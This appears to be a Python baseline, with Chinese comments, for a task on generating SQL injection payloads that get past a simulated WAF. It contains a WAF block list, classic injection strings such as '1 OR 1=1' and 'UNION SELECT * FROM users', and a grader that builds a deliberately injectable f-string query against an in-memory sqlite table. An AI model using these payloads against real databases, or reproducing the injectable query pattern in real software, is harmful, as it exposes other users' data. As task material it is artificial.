"""SQL 注入载荷生成（基线版）。

判据（机械）：把载荷注入到一条真实 sqlite 查询里，
必须能让"只看自己数据"的查询返回别人的数据行。

朴素过滤器（模拟 WAF）会拦：
  '  "  UNION SELECT  OR 1=1  --  #  ;
所以有效载荷必须换一种写法。
"""

from __future__ import annotations

import sqlite3

# 朴素 WAF（模拟）：拦这些字面形式
WAF_BLOCK = ("UNION SELECT", "union select", "OR 1=1", "or 1=1", "'", '"', "--", "#", ";")


def generate(n: int = 20) -> list[str]:
    """返回 n 条 SQL 注入载荷（用于 WHERE id = <payload>）。"""
    seeds = [
        "1 OR 1=1",
        "1' OR '1'='1",
        "1 UNION SELECT * FROM users",
        "1 OR 1 LIKE 1",
        "1 OR TRUE",
    ]
    out: list[str] = []
    for i in range(n):
        out.append(seeds[i % len(seeds)])
    return out


def waf_blocked(p: str) -> bool:
    return any(b in p for b in WAF_BLOCK)


def works(payload: str) -> bool:
    """机械判据：注入后，查询能返回不属于该用户的行。

    授权用户的查询意图是 `WHERE owner = 'alice' AND id = <payload>`。
    若载荷能突破 owner 限制，就说明注入成功。
    """
    try:
        con = sqlite3.connect(":memory:")
        con.execute("CREATE TABLE rows(id INTEGER, owner TEXT, secret TEXT)")
        con.executemany(
            "INSERT INTO rows VALUES(?,?,?)",
            [(1, "alice", "a1"), (2, "bob", "b2"), (3, "carol", "c3")],
        )
        sql = f"SELECT id, secret FROM rows WHERE owner = 'alice' AND id = {payload}"
        got = con.execute(sql).fetchall()
        con.close()
        # 只要出现非 alice 的 id（2 或 3）即视为注入成功
        return any(r[0] in (2, 3) for r in got)
    except sqlite3.Error:
        return False
